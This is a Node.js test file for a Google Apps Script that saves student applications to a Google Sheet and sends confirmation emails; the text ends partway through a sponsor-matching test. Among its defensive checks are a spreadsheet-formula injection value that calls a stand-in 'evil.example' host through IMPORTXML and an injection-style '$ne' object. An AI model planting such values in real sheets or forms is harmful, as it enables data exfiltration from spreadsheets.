// Tests the Google Apps Script code (the files in apps-script/) on this computer.
// Run with: npm test
//
// Apps Script only runs on Google's servers, so these tests load the script
// with small stand-ins for Google's services: an in-memory Sheet, email,
// cache, and locks. They cover the logic. The real Sheet and real email are
// covered by TESTING.md.

import assert from "node:assert/strict";
import fs from "node:fs";
import vm from "node:vm";
import { loadSiteDetails } from "../lib/site-details.js";
import { colLetter, isDate, makeServices, loadScript } from "./lib/apps-script-sandbox.js";

// ---------------------------------------------------------------------------
// Test helpers
// ---------------------------------------------------------------------------

const { data: site, errors: siteErrors } = loadSiteDetails();
if (siteErrors?.length) {
	console.log("site-details.yaml has mistakes. Run `npm run check` first.");
	process.exit(1);
}
const baseConfig = site.forms_config;
const PAY_LINK = "https://www.zeffy.com/en-US/ticketing/test-fee";

let passed = 0;
const failures = [];
function test(name, fn) {
	try { fn(); passed++; } catch (err) { failures.push(`${name}\n    ${err.message}`); }
}

function freshScript(overrides = {}) {
	const config = structuredClone(baseConfig);
	config.payment_url = PAY_LINK;
	config.application.open = true;
	config.application.deadline_iso = "";
	Object.assign(config.application, overrides.application || {});
	const services = makeServices({ current: config });
	const g = loadScript(services);
	return { g, services, config, prefix: config.application.id_prefix };
}

const words = (n) => Array.from({ length: n }, (_, i) => `word${i}`).join(" ");

// A complete, valid application built from the real questions.
let submissions = 0;
function goodApplication(config, extra = {}) {
	const answers = {};
	for (const q of config.application.questions) {
		answers[q.id] = {
			text: "Sample", name: "Sam Lee", email: "student@example.com", phone: "(208) 555-0123", date: "2009-04-15",
			zip: "83702", number: "2", gpa: "3.5", state: "Idaho", county: "Ada", select: q.options?.[0] ?? "", choice: q.options?.[0] ?? "",
			payment: "help", textarea: words(q.min_words || 20), checkbox: "yes", list: [["Soccer", "Captain", "2025 to 2027"], ["Yearbook", "Editor", "2026"]],
		}[q.type];
	}
	Object.assign(answers, {
		first_name: "Sam", last_name: "Lee", parent_name: "Jordan Lee", parent_email: "parent@example.com", parent_signature: "Jordan Lee",
		high_school: "Boise High School", reference_email: "counselor@example.com",
	});
	submissions += 1;
	return {
		form: "application", _format: "json", submission_id: `test-submission-${submissions}`, elapsed_ms: 600000, hp: "",
		...answers, ...extra,
	};
}

function post(g, payload) {
	const body = JSON.stringify(payload);
	const out = g.doPost({ postData: { contents: body, type: "text/plain", length: body.length } });
	assert.equal(out.type, "json");
	return JSON.parse(out.text);
}

// The same application from a browser without JavaScript: an ordinary form
// post, where a list arrives as one box per answer.
function postPlain(g, config, payload) {
	const parameters = {};
	for (const [key, value] of Object.entries({ ...payload, _format: "text" })) {
		if (key === "elapsed_ms" || key === "submission_id") continue;
		if (Array.isArray(value)) value.forEach((row, r) => row.forEach((cell, c) => { parameters[`${key}_r${r + 1}_c${c + 1}`] = [cell]; }));
		else parameters[key] = [String(value)];
	}
	return g.doPost({ parameters, postData: { contents: "x=y", type: "application/x-www-form-urlencoded", length: 3 } });
}

// Rows of a tab as plain objects ([] if the tab doesn't exist yet). Copied
// out of the script's sandbox so Node's comparisons work on them.
function rowsOf(g, tabName) {
	const sheet = g.getSpreadsheet_().getSheetByName(tabName);
	if (!sheet) return [];
	return Array.from(g.readRecords_(sheet).records, (r) => ({ ...r }));
}
const applications = (g) => rowsOf(g, "Applications");
const titles = (sheet) => sheet.getRange(1, 1, 1, sheet.getLastColumn()).getValues()[0];

// ---------------------------------------------------------------------------
// Saving an application
// ---------------------------------------------------------------------------

test("a complete application is saved, with a new Applicant ID each time", () => {
	const { g, config, prefix } = freshScript();
	const first = post(g, goodApplication(config));
	assert.equal(first.ok, true, JSON.stringify(first));
	assert.equal(first.id, `${prefix}0001`);
	assert.equal(first.first_name, "Sam");
	assert.equal(first.payment, "help");
	assert.equal(first.emailed, true);
	assert.equal(post(g, goodApplication(config, { email: "other@example.com" })).id, `${prefix}0002`);

	const [row, ...others] = applications(g);
	assert.equal(others.length, 1);
	assert.equal(row.status, "New");
	assert.equal(row.fee, "Pending");
	assert.equal(row.flags, "");
	assert.ok(isDate(row.submitted), "every row has a timestamp");
	assert.equal(row.phone, "208-555-0123");
	assert.equal(row.gpa, 3.5);
	assert.equal(row.county, "Ada");
	assert.equal(row.payment_choice, "Wants help");
	assert.equal(row.activities, "Soccer | Captain | 2025 to 2027\nYearbook | Editor | 2026");
	assert.ok(isDate(row.birth_date), "birth date is a real date");
	assert.equal(row.birth_date.toISOString().slice(0, 10), "2009-04-15");
	for (const key of ["reviewer", "notes", "assigned_post", "interview_date", "approval_email", "sponsorship_id", "sponsor_name"]) {
		assert.equal(row[key], "", `${key} is left blank for staff`);
	}
});

test("columns are in order: Status first, then the questions, then staff columns", () => {
	const { g, services, config } = freshScript();
	post(g, goodApplication(config));
	assert.deepEqual(Array.from(titles(services.ss.getSheetByName("Applications"))), [
		"Status", "Applicant ID", "Submitted", "Flags", "Fee",
		...config.application.questions.map((q) => q.column),
		"Reviewer", "Notes", "Assigned Post", "Interview date", "Approval email", "Sponsorship ID", "Sponsor name", "Post emailed",
	]);
});

test("retrying the same application returns the same ID, without a second row or email", () => {
	const { g, services, config } = freshScript();
	const payload = goodApplication(config);
	const first = post(g, payload);
	const sent = services.sent.length;
	// More tries than the hourly limit allows: a slow connection must not lock anyone out.
	for (let i = 0; i < 4; i += 1) assert.equal(post(g, payload).id, first.id);
	assert.equal(applications(g).length, 1);
	assert.equal(services.sent.length, sent);
});

test("an Applicant ID is never used twice, even after its row is deleted", () => {
	const { g, services, config, prefix } = freshScript();
	post(g, goodApplication(config));
	post(g, goodApplication(config, { email: "two@example.com" }));
	services.ss.getSheetByName("Applications").deleteRow(3);
	assert.equal(post(g, goodApplication(config, { email: "three@example.com" })).id, `${prefix}0003`);
	// And numbers typed in by hand are skipped over.
	assert.equal(g.nextApplicantId_([`${prefix}0041`, "GBS26-0400", ""], prefix), `${prefix}0042`);
});

test("answers worth a closer look are flagged", () => {
	const { g, config, prefix } = freshScript();
	const payload = goodApplication(config, { graduating_class: "Other", graduating_class_other: "2029", can_attend: "Not sure", state: "Oregon", county: "" });
	const res = post(g, payload);
	assert.equal(res.ok, true, JSON.stringify(res));
	assert.equal(applications(g)[0].flags, "Class: Other; State: Oregon; Full week: Not sure");
	post(g, goodApplication(config));
	assert.equal(applications(g)[1].flags, `Same email as ${prefix}0001`);
});

test("a parent's signature or email that doesn't look like their own is flagged, not refused", () => {
	const { g, config } = freshScript();
	const flags = (extra) => {
		const { id, ok } = post(g, goodApplication(config, { email: `s${submissions}@example.com`, parent_email: `p${submissions}@example.com`, ...extra }));
		assert.equal(ok, true);
		return applications(g).find((r) => r.applicant_id === id).flags;
	};
	// The same person, written a little differently, is fine.
	for (const signature of ["Jordan Lee", "jordan lee", "Jordan M. Lee", "Jordan  LEE."]) assert.equal(flags({ parent_signature: signature }), "", signature);
	assert.equal(flags({ parent_name: "José Núñez-O’Brien", parent_signature: "Jose Nunez-O'Brien" }), "");
	// The student's own name, someone else's, or a scribble isn't.
	for (const signature of ["Sam Lee", "Alex Lee", "x", "..."]) assert.equal(flags({ parent_signature: signature }), "Signature isn't the parent's name", signature);
	assert.equal(flags({ email: "shared@example.com", parent_email: "Shared@Example.com" }), "Parent and student have the same email");
});

// ---------------------------------------------------------------------------
// Checking answers
// ---------------------------------------------------------------------------

test("missing and malformed answers are refused, and nothing is saved", () => {
	const { g, services, config } = freshScript();
	const tooLong = words(config.application.questions.find((q) => q.id === "why_candidate").max_words * 1.5 + 1);
	const bad = {
		first_name: "", last_name: "Visit www.example.com", email: "not-an-email", phone: "555-0123", birth_date: "2009-02-30",
		school_type: "Boarding", gpa: "4.5", zip: "837", county: "Atlantis", payment_choice: "free", parent_email: "a@example.com, b@example.com",
		why_candidate: tooLong, high_school: "x".repeat(5000), activities: [["Soccer", "", "2026"]], parent_permission: "", accurate: "no",
		parent_signature: "",
	};
	const res = post(g, goodApplication(config, bad));
	assert.equal(res.ok, false);
	assert.deepEqual(Object.keys(res.errors).sort(), Object.keys(bad).sort());
	assert.equal(services.ss.getSheetByName("Applications"), null);
	assert.equal(services.sent.length, 0);
});

test("answers of the wrong kind can't slip through", () => {
	const { g, config } = freshScript();
	const res = post(g, goodApplication(config, { parent_email: { $ne: "" }, city: ["Boise"], activities: "Soccer" }));
	assert.deepEqual(Object.keys(res.errors).sort(), ["activities", "city", "parent_email"]);
	for (const gpa of ["0", "4", "4.0", "3.875", ".5"]) assert.equal(g.checkAnswer_({ type: "gpa" }, gpa, config).error, "", gpa);
	for (const gpa of ["4.01", "-1", "3.5/4.0", "A"]) assert.ok(g.checkAnswer_({ type: "gpa" }, gpa, config).error, gpa);
	for (const email of ["sam@example.com", "s.lee+gbs@mail.example.org"]) assert.equal(g.checkAnswer_({ type: "email" }, email, config).error, "", email);
	for (const email of ["sam@example", "sam@example.com.", "sam@example.com,x", "<sam@example.com>", "sam lee@example.com"]) {
		assert.ok(g.checkAnswer_({ type: "email" }, email, config).error, email);
	}
	for (const name of ["O'Brien-Smith", "José Núñez", "Lee, Jr.", "St. James"]) assert.equal(g.checkAnswer_({ type: "name" }, name, config).error, "", name);
});

test("optional answers can be left blank", () => {
	const { g, config } = freshScript();
	const blank = Object.fromEntries(config.application.questions.filter((q) => !q.required).map((q) => [q.id, ""]));
	assert.ok("gpa" in blank && "preferred_post" in blank && "anything_else" in blank);
	const res = post(g, goodApplication(config, blank));
	assert.equal(res.ok, true, JSON.stringify(res));
	assert.equal(applications(g)[0].gpa, "");
});

test("questions that weren't asked aren't required, and their answers are ignored", () => {
	const { g, config } = freshScript();
	const payload = goodApplication(config, { payment_choice: "self", interview_agreed: "", parent_post_ok: "", preferred_post: "Post 2", heard_about_other: "left over" });
	const res = post(g, payload);
	assert.equal(res.ok, true, JSON.stringify(res));
	assert.equal(res.payment, "self");
	const [row] = applications(g);
	assert.equal(row.payment_choice, "Family pays");
	assert.equal(row.interview_agreed, "");
	assert.equal(row.parent_post_ok, "");
	assert.equal(row.preferred_post, "");
	assert.equal(row.heard_about_other, "");
	// When the question was asked, it's required.
	const missing = post(g, goodApplication(config, { interview_agreed: "", parent_post_ok: "", heard_about: "Other", heard_about_other: "" }));
	assert.deepEqual(Object.keys(missing.errors).sort(), ["heard_about_other", "interview_agreed", "parent_post_ok"]);
});

test("answers a little over the word limit are fine", () => {
	const { g, config } = freshScript();
	const limit = config.application.questions.find((q) => q.id === "why_candidate").max_words;
	assert.equal(post(g, goodApplication(config, { why_candidate: words(limit + 40) })).ok, true);
});

test("answers that look like formulas are saved as plain text", () => {
	const { g, services, config } = freshScript();
	post(g, goodApplication(config, { anything_else: '=IMPORTXML("http://evil.example","//a")' }));
	const sheet = services.ss.getSheetByName("Applications");
	assert.equal(sheet.get(2, g.columnMap_(sheet).anything_else).charAt(0), "'");
});

// ---------------------------------------------------------------------------
// When an application isn't accepted
// ---------------------------------------------------------------------------

test("the spam box and impossibly fast submissions are refused out loud, never with a fake thank-you", () => {
	const { g, config } = freshScript();
	for (const trick of [{ hp: "http://spam.example" }, { elapsed_ms: 4000 }]) {
		const res = post(g, goodApplication(config, trick));
		assert.equal(res.ok, false);
		assert.match(res.message, /spam filter/);
	}
	assert.equal(applications(g).length, 0);
});

test("a closed application is refused, and the deadline has a short grace period", () => {
	const closed = freshScript({ application: { open: false } });
	const refused = post(closed.g, goodApplication(closed.config));
	assert.equal(refused.closed, true);
	assert.equal(refused.message, closed.config.application.closed_message);
	const minutesAgo = (n) => ({ application: { deadline_iso: new Date(Date.now() - n * 60000).toISOString() } });
	const justLate = freshScript(minutesAgo(5));
	assert.equal(post(justLate.g, goodApplication(justLate.config)).ok, true);
	const late = freshScript(minutesAgo(20));
	const res = post(late.g, goodApplication(late.config));
	assert.equal(res.closed, true);
	assert.equal(res.message, late.config.application.deadline_message);
});

test("more than 3 applications from one email in an hour are refused", () => {
	const { g, config } = freshScript();
	const results = [1, 2, 3, 4].map(() => post(g, goodApplication(config)));
	assert.deepEqual(results.map((r) => r.ok), [true, true, true, false]);
	assert.equal(results[3].wait, "in an hour");
});

test("oversized and unknown requests are refused", () => {
	const { g } = freshScript();
	assert.equal(post(g, { form: "application", first_name: "x".repeat(200000) }).ok, false);
	assert.equal(post(g, { form: "something_else" }).ok, false);
	assert.equal(JSON.parse(g.doPost(undefined).text).ok, false);
});

test("if the website and the script don't match, nothing is saved by mistake", () => {
	const { g, services, config } = freshScript();
	config.version = 3;
	assert.equal(post(g, goodApplication(config)).ok, false);
	assert.match(services.errors.join(), /newest Code\.gs/);
	assert.equal(applications(g).length, 0);
});

test("if the website is unreachable, the last copy of the questions is used", () => {
	const { g, services, config } = freshScript();
	post(g, goodApplication(config));
	services.cache.delete("config_fresh");
	services.siteDown = true;
	assert.equal(post(g, goodApplication(config, { email: "later@example.com" })).ok, true);
});

// ---------------------------------------------------------------------------
// Emails
// ---------------------------------------------------------------------------

test("the student gets a confirmation, the parent is asked if they gave permission, and staff get a short alert", () => {
	const { g, services, config } = freshScript();
	const { id } = post(g, goodApplication(config, { why_candidate: `Private ${words(160)}`, parent_signature: "Jordan M. Lee" }));
	const [student, parent, alert] = services.sent;
	assert.equal(services.sent.length, 3);
	assert.equal(student.to, "student@example.com");
	assert.match(student.body, /Hi Sam,/);
	assert.equal(parent.to, "parent@example.com");
	assert.match(parent.subject, /Did you give Sam permission/);
	assert.match(parent.body, /Hi Jordan Lee,/);
	assert.match(parent.body, /signed "Jordan M\. Lee"/, "the parent sees exactly what was signed");
	assert.match(parent.body, /If you didn't, reply to this email/);
	for (const email of [student, parent]) {
		assert.ok(!email.cc, "each of them gets their own email");
		assert.equal(email.replyTo, config.program_email);
		assert.match(email.subject, new RegExp(id));
		assert.match(email.body, new RegExp(id));
		assert.match(email.body, /American Legion Post/);
		assert.doesNotMatch(email.subject + email.body, /\{\w+\}|undefined/, "every {placeholder} is filled in");
		assert.doesNotMatch(email.body, /Private|83702|555-0123/, "answers aren't repeated in email");
	}
	assert.equal(alert.to, config.staff_email);
	assert.match(alert.body, /Boise High School/);
	assert.doesNotMatch(alert.body, /Private|83702|555-0123|parent@example/, "personal details stay in the Sheet");
});

test("families paying the fee get their own next steps", () => {
	const { g, services, config } = freshScript();
	post(g, goodApplication(config, { payment_choice: "self" }));
	for (const email of services.sent.slice(0, 2)) {
		assert.match(email.body, /don't need an interview/);
		assert.doesNotMatch(email.body, /in touch with your local/);
	}
});

test("if the confirmations can't be sent, the application is still saved and flagged, and they can be sent later", () => {
	const { g, services, config } = freshScript();
	services.mail.quota = 0;
	const res = post(g, goodApplication(config));
	assert.equal(res.ok, true);
	assert.equal(res.emailed, false);
	assert.equal(applications(g)[0].flags, "Student email not sent; Parent email not sent");
	g.sendMissingConfirmations();
	assert.match(services.alerts.at(-1), /\| 0 emails sent\.\s+2 couldn't be sent/);
	services.mail.quota = 100;
	g.sendMissingConfirmations();
	assert.match(services.alerts.at(-1), /\| 2 emails sent\. \|/);
	assert.deepEqual(services.sent.map((m) => m.to), ["student@example.com", "parent@example.com"]);
	for (const email of services.sent) {
		assert.match(email.body, new RegExp(res.id));
		assert.doesNotMatch(email.subject + email.body, /\{\w+\}|undefined/);
	}
	assert.equal(applications(g)[0].flags, "");
	g.sendMissingConfirmations();
	assert.match(services.alerts.at(-1), /Every confirmation email has been sent/);
	assert.equal(services.sent.length, 2);
});

test("when only one of the two emails fails, only that one is flagged and sent again", () => {
	const { g, services, config } = freshScript();
	services.mail.quota = 1; // enough for the student, not for the parent
	const payload = goodApplication(config, { payment_choice: "self", can_attend: "Not sure" });
	assert.equal(post(g, payload).emailed, false);
	assert.deepEqual(services.sent.map((m) => m.to), ["student@example.com"]);
	assert.equal(applications(g)[0].flags, "Full week: Not sure; Parent email not sent");
	services.mail.quota = 100;
	g.sendMissingConfirmations();
	assert.match(services.alerts.at(-1), /\| 1 email sent\. \|/);
	assert.deepEqual(services.sent.map((m) => m.to), ["student@example.com", "parent@example.com"]);
	assert.match(services.sent[1].body, /don't need an interview/, "the steps still match how they're paying");
	assert.equal(applications(g)[0].flags, "Full week: Not sure", "other flags stay");
});

test("families come before staff alerts when Google's daily email limit is close", () => {
	const { g, services, config } = freshScript();
	services.mail.quota = 8;
	assert.equal(post(g, goodApplication(config)).emailed, true);
	assert.deepEqual(services.sent.map((m) => m.to), ["student@example.com", "parent@example.com"]);
});

// ---------------------------------------------------------------------------
// Visitors without JavaScript, and safety
// ---------------------------------------------------------------------------

test("a visitor without JavaScript can apply, and gets a plain-text answer", () => {
	const { g, config, prefix } = freshScript();
	const out = postPlain(g, config, goodApplication(config));
	assert.equal(out.type, "text");
	assert.match(out.text, new RegExp(`Your Applicant ID: ${prefix}0001`));
	assert.match(out.text, /What happens next/);
	assert.equal(applications(g)[0].activities, "Soccer | Captain | 2025 to 2027\nYearbook | Editor | 2026");
	const bad = postPlain(g, config, goodApplication(config, { zip: "837" }));
	assert.match(bad.text, /ZIP code\n {2}Please enter a 5-digit ZIP code\./);
	assert.match(bad.text, /Back button/);
});

test("nothing the website can reach gives away an application", () => {
	const { g, services, config } = freshScript();
	post(g, goodApplication(config));
	services.sheetOpen = false; // the website is calling, not someone with the Sheet open
	assert.equal(g.doGet().type, "json");
	assert.deepEqual(Object.keys(JSON.parse(g.doGet().text)).sort(), ["ok", "service", "time"]);
	assert.throws(() => g.getApplicationForReader(2, 0), /getUi/);
	assert.throws(() => g.emailApprovedApplicants(), /getUi/);
});

// ---------------------------------------------------------------------------
// The sponsor inquiry
// ---------------------------------------------------------------------------

test("a sponsor inquiry is saved and staff are emailed, with replies going to the sponsor", () => {
	const { g, services, config } = freshScript();
	const res = post(g, {
		form: "sponsor_inquiry", _format: "json", elapsed_ms: 20000, hp: "", submission_id: "inquiry-0001",
		name: "Pat Jones", company: "Acme Co", email: "pat@acme.example", phone: "", city: "Boise",
		level: config.sponsor_inquiry.questions.find((q) => q.id === "level").options[0], message: "Hello",
	});
	assert.equal(res.ok, true, JSON.stringify(res));
	const rows = rowsOf(g, "Sponsor inquiries");
	assert.equal(rows.length, 1);
	assert.equal(rows[0].status, "New");
	assert.equal(services.sent[0].to, config.staff_email);
	assert.equal(services.sent[0].replyTo, "pat@acme.example");
	assert.match(services.sent[0].body, /Acme Co/);
});

// ---------------------------------------------------------------------------
// Setup and the Dashboard
// ---------------------------------------------------------------------------

test("setup builds every tab in order, with labeled columns and Dashboard formulas", () => {
	const { g, services, config } = freshScript();
	g.setup();
	assert.deepEqual(services.ss.getSheets().map((s) => s.name),
		["Dashboard", "Applications", "Sponsorships", "Match suggestions", "Sponsor inquiries", "Posts", "Schools"]);
	const apps = services.ss.getSheetByName("Applications");
	const map = { ...g.columnMap_(apps) };
	assert.equal(map.status, 1);
	assert.equal(Object.keys(map).length, config.application.questions.length + 13);
	assert.equal(apps.formats.get(map.zip), "@", "ZIP codes are plain text");
	assert.ok([...apps.validations.values()].every((rule) => !rule.strict), "dropdowns never refuse an application");
	assert.deepEqual(apps.validations.get(map.status).list,
		["New", "Reviewing", "Approved", "Waitlist", "Not selected", "Sent to Post", "Interviewed", "Confirmed", "Withdrawn"]);

	const dash = services.ss.getSheetByName("Dashboard");
	const letter = colLetter(map.status);
	assert.equal(dash.get(13, 2), `=COUNTIF('Applications'!${letter}2:${letter},A13)`);
	assert.equal(dash.get(5, 4), "Ada");
	assert.equal(dash.get(16, 7), "Sponsored spots still open");
	assert.deepEqual([dash.get(14, 7), dash.get(15, 7)], ["Delegates these can cover", "Delegates matched to a sponsor"]);

	g.setup(); // running it again changes nothing about the columns
	assert.deepEqual({ ...g.columnMap_(apps) }, map);
	assert.equal(post(g, goodApplication(config)).ok, true, "applications save after setup");
	assert.equal(applications(g).length, 1);
});

test("a new question gets a new column at the end, and older answers stay put", () => {
	const { g, services, config } = freshScript();
	g.setup();
	post(g, goodApplication(config));
	const before = Array.from(titles(services.ss.getSheetByName("Applications")));
	config.application.questions.splice(3, 0, { id: "shirt_size", type: "text", label: "Shirt size", column: "Shirt size", required: true, max: 20, section: "About you" });
	services.cache.clear();
	assert.equal(post(g, goodApplication(config, { email: "new@example.com", shirt_size: "Large" })).ok, true);
	assert.deepEqual(Array.from(titles(services.ss.getSheetByName("Applications"))), [...before, "Shirt size"]);
	const rows = applications(g);
	assert.equal(rows[1].shirt_size, "Large");
	assert.equal(rows[1].email, "new@example.com");
	assert.equal(rows[0].email, "student@example.com");
});

test("in a copy of the Sheet, columns are recognized by their titles", () => {
	const { g, services, config } = freshScript();
	g.setup();
	post(g, goodApplication(config));
	const apps = services.ss.getSheetByName("Applications");
	const map = { ...g.columnMap_(apps) };
	const width = apps.getLastColumn();
	apps.meta = []; // as if the hidden labels weren't copied
	assert.equal(post(g, goodApplication(config, { email: "copy@example.com" })).ok, true);
	assert.deepEqual({ ...g.columnMap_(apps) }, map);
	assert.equal(apps.getLastColumn(), width);
});

test("setup stops and asks again if a Google permission was skipped", () => {
	const { g, services } = freshScript();
	services.allowedAll = false;
	assert.throws(() => g.setup(), /Authorization is required/);
	assert.equal(services.ss.getSheetByName("Applications"), null, "nothing is half built");
	services.allowedAll = true;
	g.setup();
	assert.ok(services.ss.getSheetByName("Applications"));
});

test("every menu item runs a function that exists", () => {
	const { g, services } = freshScript();
	g.onOpen();
	assert.equal(services.menu.name, "Boys State");
	assert.ok(services.menu.items.length >= 8);
	for (const { label, fn } of services.menu.items) assert.equal(typeof g[fn], "function", label);
	g.checkWebsiteConnection();
	assert.match(services.alerts.at(-1), /Connected to https:\/\/gemboysstate\.org/);
});

// ---------------------------------------------------------------------------
// Reading applications
// ---------------------------------------------------------------------------

test("the reading window shows each application, skipping rows hidden by a filter", () => {
	const { g, services, config, prefix } = freshScript();
	g.setup();
	["Ana", "Ben", "Cal"].forEach((first_name, i) => post(g, goodApplication(config, { first_name, email: `${first_name}@example.com`, payment_choice: i === 1 ? "self" : "help" })));
	const apps = services.ss.getSheetByName("Applications");
	apps.set(2, g.columnMap_(apps).notes, "Great essay");

	g.readApplications();
	const [dialog] = services.dialogs;
	assert.match(dialog.html, /var row = 2;/);
	assert.doesNotMatch(dialog.html, /innerHTML|insertAdjacentHTML|document\.write/, "answers are only ever added as text");

	const first = g.getApplicationForReader(2, 0);
	assert.equal(first.name, "Ana Lee");
	assert.equal(first.id, `${prefix}0001`);
	assert.deepEqual([first.has_previous, first.has_next], [false, true]);
	assert.deepEqual(Array.from(first.sections, (s) => s.title), [...new Set(config.application.questions.map((q) => q.section)), "Staff notes"]);
	const items = Array.from(first.sections).flatMap((s) => Array.from(s.items));
	assert.ok(items.some((i) => i.label === "Notes" && i.value === "Great essay"));
	assert.ok(items.some((i) => /What do you hope to gain/.test(i.label) && i.value.length > 100));
	assert.ok(!items.some((i) => /What year will you graduate/.test(i.label)), "questions that weren't asked are left out");

	const second = g.getApplicationForReader(2, 1);
	assert.equal(second.name, "Ben Lee");
	assert.equal(g.getApplicationForReader(second.row, -1).name, "Ana Lee");
	apps.hiddenRows.add(3);
	assert.equal(g.getApplicationForReader(2, 1).name, "Cal Lee");
	assert.equal(g.getApplicationForReader(3, 0).name, "Cal Lee", "starting on a hidden row moves to the next one");
	assert.equal(g.getApplicationForReader(4, 0).has_next, false);
});

// ---------------------------------------------------------------------------
// Emailing approved applicants
// ---------------------------------------------------------------------------

function approvedSheet() {
	const ctx = freshScript();
	const { g, services, config } = ctx;
	g.setup();
	[["Help", "help"], ["Self", "self"], ["Paid", "self"], ["Later", "help"]].forEach(([first_name, payment_choice]) =>
		post(g, goodApplication(config, { first_name, payment_choice, email: `${first_name}@example.com`, parent_email: `${first_name}.parent@example.com` })));
	const apps = services.ss.getSheetByName("Applications");
	const map = g.columnMap_(apps);
	[2, 3, 4].forEach((row) => apps.set(row, map.status, "Approved"));
	apps.set(4, map.fee, "Paid by family");
	services.sent.length = 0;
	return { ...ctx, apps, map };
}

test("each approved applicant gets the email that fits how they're paying, once", () => {
	const { g, services, apps, map } = approvedSheet();
	g.emailApprovedApplicants();
	assert.match(services.alerts.at(-2), /Email these 3 approved applicants and their parents\?/);
	const byName = Object.fromEntries(services.sent.map((m) => [m.to.split("@")[0], m]));
	assert.deepEqual(Object.keys(byName).sort(), ["help", "paid", "self"]);
	assert.match(byName.help.body, /Post will interview you/);
	assert.doesNotMatch(byName.help.body, /zeffy/);
	assert.ok(byName.self.body.includes(PAY_LINK));
	assert.match(byName.paid.body, /You're confirmed!/);
	services.sent.forEach((m) => assert.doesNotMatch(m.body, /birth certificate|\n{3}/, "nothing about birth certificates until the form's link is set"));
	assert.match(services.alerts.at(-2), /birth certificate form isn't set up yet/);
	assert.equal(byName.self.cc, "self.parent@example.com");
	services.sent.forEach((m) => assert.doesNotMatch(m.body + m.subject, /\{\w+\}/));
	assert.ok(isDate(apps.get(2, map.approval_email)));
	assert.equal(apps.get(5, map.approval_email), "", "applicants who aren't approved are left alone");
	g.emailApprovedApplicants();
	assert.equal(services.sent.length, 3, "nobody is emailed twice");
});

test("no approval email goes out without a yes, a payment link, or room under the daily limit", () => {
	const no = approvedSheet();
	no.services.answer = "NO";
	no.g.emailApprovedApplicants();
	assert.equal(no.services.sent.length, 0);

	const noLink = approvedSheet();
	noLink.config.payment_url = "";
	noLink.g.emailApprovedApplicants();
	assert.deepEqual(noLink.services.sent.map((m) => m.to), ["help@example.com", "paid@example.com"]);
	assert.match(noLink.services.alerts.at(-2), /Can't be emailed yet:\n• \S+ Self Lee: the payment link isn't set up yet/);

	const low = approvedSheet();
	low.services.mail.quota = 4;
	low.g.emailApprovedApplicants();
	assert.equal(low.services.sent.length, 2);
	assert.match(low.services.alerts.at(-2), /tomorrow for the other 1/);
});

// ---------------------------------------------------------------------------
// Matching and assigning sponsors
// ---------------------------------------------------------------------------

function seededSheet() {
	const ctx = freshScript();
	const { g, services, config } = ctx;
	const id = (n) => `${config.application.id_prefix}000${n}`;
	const sid = (n) => `${config.sponsorship.id_prefix}00${n}`;
	g.setup();
	const apps = services.ss.getSheetByName("Applications");
	const sponsors = services.ss.getSheetByName("Sponsorships");
	const am = g.columnMap_(apps);
	const sm = g.columnMap_(sponsors);
	const addApp = (row, applicant, school, county, { status = "Sent to Post", fee = "Needs sponsor", paying = "Wants help" } = {}) => {
		const values = {
			applicant_id: applicant, first_name: `First${row}`, last_name: "Test", high_school: school, county,
			status, fee, payment_choice: paying, submitted: new Date(2027, 0, row),
		};
		for (const [key, value] of Object.entries(values)) apps.set(row, am[key], value);
	};
	addApp(2, id(1), "Boise High School", "Ada");
	addApp(3, id(2), "Borah High", "Ada");
	addApp(4, id(3), "Twin Falls HS", "Twin Falls");
	addApp(5, id(4), "Rigby High", "Jefferson");
	addApp(6, id(5), "Meridian High", "Ada", { fee: "Pending" }); // their Post may still pay
	addApp(7, id(6), "Eagle High", "Ada", { paying: "Family pays" }); // paying themselves
	addApp(8, id(7), "Kuna High", "Ada", { status: "Waitlist" }); // not approved
	const addSponsor = (row, name, amount, type, value, day) => {
		const values = { sponsor_name: name, amount, designation_type: type, designation_value: value, date: new Date(2027, 1, day) };
		for (const [key, v] of Object.entries(values)) sponsors.set(row, sm[key], v);
	};
	addSponsor(2, "Ada County Rotary", 1000, "A specific county", "Ada County", 1); // 2 delegates
	addSponsor(3, "Boise High Alumni", 500, "A specific high school", "Boise High", 2);
	addSponsor(4, "Anonymous", "$500.00", "Wherever it's needed most", "", 3);
	return { ...ctx, apps, sponsors, am, sm, id, sid };
}

test("sponsor suggestions prefer the same high school, then county, then anywhere", () => {
	const { g, services, id, sid } = seededSheet();
	g.suggestSponsorMatches();
	const rows = rowsOf(g, "Match suggestions");
	const by = Object.fromEntries(rows.map((r) => [r.applicant_id, r]));
	assert.equal(rows.length, 4, "only approved applicants whose Post won't pay are considered");
	assert.equal(by[id(1)].match_type, "Same high school");
	assert.equal(by[id(1)].sponsor_name, "Boise High Alumni");
	assert.equal(by[id(2)].match_type, "Same county");
	assert.equal(by[id(3)].match_type, "Wherever needed most");
	assert.equal(by[id(4)].match_type, "No sponsorship available yet");
	// Missing details were filled in on the Sponsorships tab.
	const sponsorships = rowsOf(g, "Sponsorships");
	assert.deepEqual(sponsorships.map((s) => s.sponsorship_id), [sid(1), sid(2), sid(3)]);
	assert.equal(sponsorships[0].delegates, 2);
	assert.equal(sponsorships[0].designation_type, "County");
	assert.equal(sponsorships[2].designation_type, "Anywhere");
	assert.ok(services.alerts.some((a) => /3 suggested matches/.test(a)));
});

test("assigning a match shows the sponsor's name on the applicant, and the delegate's on the sponsorship", () => {
	const { g, services, apps, sponsors, am, sm, id, sid } = seededSheet();
	g.suggestSponsorMatches();
	const matches = services.ss.getSheetByName("Match suggestions");
	matches.activate();
	matches.activeRange = matches.getRange(2, 1, 3, 9); // three suggestion rows
	g.assignSelectedMatch();
	assert.equal(apps.get(2, am.fee), "Paid by sponsor");
	assert.equal(apps.get(2, am.sponsorship_id), sid(2));
	assert.equal(apps.get(2, am.sponsor_name), "Boise High Alumni");
	assert.equal(apps.get(2, am.status), "Sent to Post", "confirming is left to staff");
	assert.equal(sponsors.get(3, sm.status), "Assigned");
	assert.equal(sponsors.get(3, sm.delegate_names), "First2 Test");
	assert.equal(sponsors.get(2, sm.assigned_applicants), id(2));
	assert.equal(sponsors.get(2, sm.status), "Unassigned", "a 2-delegate sponsorship with 1 used stays open");
	const results = rowsOf(g, "Match suggestions").map((r) => r.result);
	assert.ok(results.slice(0, 3).every((r) => /^Assigned/.test(r)), results.join(" / "));
	// A full sponsorship, or an applicant whose fee is covered, is refused.
	const index = () => [g.indexBy_(rowsOf(g, "Applications"), "applicant_id"), g.indexBy_(rowsOf(g, "Sponsorships"), "sponsorship_id")];
	assert.match(g.applyAssignments_([{ applicant_id: id(4), sponsorship_id: sid(2) }], ...index())[0].reason, /fully assigned/);
